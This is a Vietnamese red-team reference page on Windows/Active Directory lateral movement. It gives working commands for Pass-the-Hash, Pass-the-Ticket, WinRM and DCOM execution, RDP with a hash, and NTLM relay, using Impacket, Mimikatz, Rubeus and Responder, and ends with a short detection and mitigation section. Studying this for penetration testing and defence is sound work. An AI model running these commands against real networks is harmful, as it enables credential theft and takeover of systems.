---
description: "Kỹ thuật Di chuyển ngang trong mạng nội bộ Windows/AD (MITRE ATT&CK TA0008): Pass-the-Hash, Pass-the-Ticket, PsExec, WMI, WinRM, DCOM, RDP Restricted Admin và NTLM Relay."
---

# Lateral Movement Techniques

**Lateral Movement (`TA0008`)** là quá trình sử dụng thông tin xác thực hoặc vé phiên hợp lệ thu thập được để di chuyển từ máy trạm ban đầu sang các máy chủ giá trị cao hơn (File Server, Database Server, Jumpbox, Domain Controller).

---

## 1. Pass-the-Hash (PtH) & Overpass-the-Hash (`T1550.002`)

Giao thức xác thực **NTLM** không yêu cầu mật khẩu dạng rõ mà sử dụng trực tiếp **NT Hash** của người dùng để tính toán phản hồi xác thực:

### 1.1. Từ máy tấn công Linux (Impacket / NetExec)
```bash
# Thực thi lệnh qua SMB bằng Impacket (truyền định dạng LMHASH:NTHASH)
impacket-wmiexec -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 corp.local/Administrator@10.10.10.20

# Kiểm tra tài khoản hash có quyền quản trị trên các máy khác
netexec smb 10.10.10.0/24 -u Administrator -H 31d6cfe0d16ae931b73c59d7e0c089c0 -x "whoami"
```

### 1.2. Từ máy Windows đã chiếm quyền (Mimikatz)
```cmd
:: Mở tiến trình mới nạp sẵn NTLM Hash của tài khoản mục tiêu (Overpass-the-Hash nếu kèm AES key)
mimikatz.exe "privilege::debug" "sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:31d6cfe0d16ae931b73c59d7e0c089c0 /run:powershell.exe" "exit"
```

---

## 2. Pass-the-Ticket (PtT) (`T1550.003`)

Sử dụng trực tiếp **Kerberos Ticket (TGT hoặc TGS)** trích xuất từ bộ nhớ `lsass.exe` để xác thực sang máy chủ đích mà không cần biết mật khẩu hay NTLM Hash:

### 2.1. Trên Windows (Rubeus / Mimikatz)
```cmd
:: Xuất toàn bộ ticket hiện có trong bộ nhớ bằng Rubeus
.\Rubeus.exe dump /nowrap

:: Nạp vé Kerberos (.kirbi hoặc chuỗi Base64) vào phiên làm việc hiện tại
.\Rubeus.exe ptt /ticket:doIFgjCCBX6gAwIBBaEDAgEW...

:: Kiểm tra danh sách vé đã nạp và truy cập tài nguyên từ xa
klist
dir \\dc01.corp.local\c$
```

### 2.2. Chuyển đổi Ticket sang Linux và dùng với Impacket
```bash
# Chuyển định dạng vé Windows (.kirbi) sang định dạng Linux (.ccache)
impacket-ticketConverter admin.kirbi admin.ccache

# Khai báo biến môi trường KRB5CCNAME và kết nối không cần mật khẩu (-k -no-pass)
export KRB5CCNAME=admin.ccache
impacket-smbexec -k -no-pass corp.local/Administrator@dc01.corp.local
```

---

## 3. So sánh Các Phương thức Thực thi Từ xa (`T1021`)

| Phương thức | Cổng mạng | Cơ chế & Tiến trình sinh ra trên máy đích | Mức độ để lại dấu vết |
| :--- | :---: | :--- | :--- |
| **PsExec / SMBExec** | `445` (SMB) | Tải tệp dịch vụ lên `ADMIN$` và tạo Service mới (Event ID `7045` / `4697`). | **Rất cao** (dễ bị EDR chặn ngay). |
| **WMI (`wmiexec`)** | `135` + Dynamic RPC | Thực thi lệnh qua WMI; tiến trình `wmiprvse.exe` sinh ra `cmd.exe` / `powershell.exe`. | **Trung bình** (không tạo service mới). |
| **WinRM (`evil-winrm`)** | `5985` / `5986` | Quản trị từ xa qua PowerShell Remoting; tiến trình `wsmprovhost.exe` thực thi lệnh. | **Thấp – Trung bình** (giống hành vi Admin hợp pháp). |
| **DCOM** | `135` + Dynamic RPC | Lạm dụng đối tượng COM (`MMC20.Application`, `ShellWindows`) để chạy lệnh từ xa. | **Thấp** (ít tổ chức giám sát chi tiết DCOM). |
| **Scheduled Tasks (`atexec`)** | `445` / `135` | Tạo tác vụ định kỳ chạy 1 lần rồi tự xóa (Event ID `4698` / `4699`). | **Trung bình – Cao**. |

### Lệnh thực chiến tiêu biểu
```bash
# Kết nối shell tương tác qua WinRM (hỗ trợ upload/download và nạp script trực tiếp)
evil-winrm -i 10.10.10.20 -u Administrator -H 31d6cfe0d16ae931b73c59d7e0c089c0

# Thực thi qua DCOM (MMC20.Application)
impacket-dcomexec -object MMC20 -hashes :31d6cfe0d16ae931b73c59d7e0c089c0 corp.local/Administrator@10.10.10.20
```

---

## 4. RDP & Restricted Admin Mode (`T1021.001`)

Khi máy đích bật tính năng **Restricted Admin Mode**, Red Team có thể đăng nhập giao diện đồ họa **RDP (`3389`)** chỉ bằng **NTLM Hash** mà không cần mật khẩu rõ (đồng thời tránh để lại thông tin xác thực trong bộ nhớ của máy đích):

```bash
# Từ Linux dùng xfreerdp đăng nhập RDP bằng NTLM Hash
xfreerdp /v:10.10.10.20 /u:Administrator /pth:31d6cfe0d16ae931b73c59d7e0c089c0 +clipboard
```

---

## 5. NTLM Relay Attacks (`T1557.001`)

Nếu các máy chủ trong mạng nội bộ **tắt SMB Signing** (`Signing: False`), Red Team có thể chặn bắt yêu cầu xác thực NTLM từ một máy nạn nhân (qua đầu độc LLMNR/NBT-NS hoặc ép xác thực bằng PetitPotam/PrinterBug) và chuyển tiếp (Relay) sang máy chủ khác để lấy shell hoặc trích xuất SAM:

```bash
# 1. Liệt kê các máy tắt SMB Signing và xuất danh sách mục tiêu
netexec smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# 2. Chạy Responder (tắt SMB và HTTP server trong Responder.conf để nhường cổng cho ntlmrelayx)
sudo responder -I eth0 -dw

# 3. Chuyển tiếp xác thực NTLM sang danh sách mục tiêu để dump SAM hoặc chạy lệnh
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"
```

---

## Góc nhìn Phòng thủ (Blue Team Detection)
* **Dấu hiệu hành vi:**
  * Sự kiện đăng nhập mạng **`4624` (Logon Type `3`)** hoặc **`4624` (Logon Type `10` — RDP)** từ một máy trạm thường sang nhiều máy trạm/máy chủ khác nhau.
  * Tiến trình `wmiprvse.exe` hoặc `wsmprovhost.exe` sinh ra tiến trình con `cmd.exe` / `powershell.exe` với chuỗi lệnh mã hóa Base64 (`Sysmon Event ID 1`).
* **Khắc phục:** Bật bắt buộc **SMB Signing** trên toàn bộ máy trạm và máy chủ qua Group Policy; vô hiệu hóa giao thức cũ **LLMNR** và **NetBIOS-NS**; đưa tài khoản quản trị vào nhóm **Protected Users** để chặn xác thực NTLM và giới hạn thời hạn vé Kerberos.